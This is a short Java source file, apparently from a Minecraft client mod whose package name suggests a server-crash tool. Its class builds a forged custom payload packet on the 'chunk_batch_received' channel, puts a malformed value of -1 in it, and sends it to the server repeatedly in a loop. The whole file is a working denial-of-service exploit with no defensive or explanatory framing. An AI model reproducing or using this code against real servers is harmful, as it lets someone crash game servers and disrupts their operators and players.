package com.baosmp.baocrashv10.modules;
import net.minecraft.network.packet.c2s.common.CustomPayloadC2SPacket;
import net.minecraft.network.packet.CustomPayload;
import net.minecraft.util.Identifier;
import io.netty.buffer.Unpooled;
import net.minecraft.network.PacketByteBuf;
import com.baosmp.baocrashv10.helpers.PacketHelper;
public class Test2 {
    public record ChunkBatchPayload(Identifier id, PacketByteBuf data) implements CustomPayload {
        @Override public Id<? extends CustomPayload> getId() { return new Id<>(id); }
    }
    public static void send(int packets) {
        PacketByteBuf buf = new PacketByteBuf(Unpooled.buffer());
        buf.writeVarInt(-1); 
        CustomPayloadC2SPacket pkt = new CustomPayloadC2SPacket(new ChunkBatchPayload(Identifier.of("minecraft", "chunk_batch_received"), buf));
        for (int i = 0; i < packets; i++) PacketHelper.send(pkt);
    }
}